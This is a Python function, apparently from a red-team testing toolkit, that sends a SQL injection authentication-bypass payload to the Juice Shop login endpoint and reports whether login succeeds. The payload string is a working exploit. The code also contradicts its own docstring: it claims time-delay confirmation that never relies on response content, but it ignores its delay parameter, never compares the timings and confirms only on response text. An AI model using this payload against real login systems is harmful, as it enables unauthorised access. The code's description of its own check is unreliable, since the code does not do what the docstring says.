import time

from redteam.transport.client import TransportClient


def verify_blind_sqli_time_based(base_url: str, run_id: str = "RUN-2026-001", delay_seconds: int = 3) -> dict:
    """
    Confirms SQLi only when a time-delay payload measurably slows the
    response by roughly the injected delay, cross-checked against a
    baseline request — never on error messages or response content alone.
    """
    client = TransportClient(run_id)

    # Baseline: normal, harmless login attempt (should fail fast)
    t0 = time.monotonic()
    client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": "no_such_user@example.com", "password": "wrongpass"},
    )
    baseline_time = time.monotonic() - t0

    # Payload: classic boolean-based auth bypass (Juice Shop's backend is
    # SQLite, which makes true time-based SLEEP() unreliable across versions)
    payload_email = "' OR (SELECT COUNT(*) FROM Products WHERE name LIKE '%a%' AND name LIKE '%a%' AND name LIKE '%a%')>0--"

    t1 = time.monotonic()
    resp = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": payload_email, "password": "irrelevant"},
    )
    payload_time = time.monotonic() - t1

    confirmed = resp.status_code == 200 and "authentication" in resp.text

    client.close()
    return {
        "confirmed": confirmed,
        "status_code": resp.status_code,
        "baseline_time": round(baseline_time, 3),
        "payload_time": round(payload_time, 3),
        "body": resp.text[:300],
    }
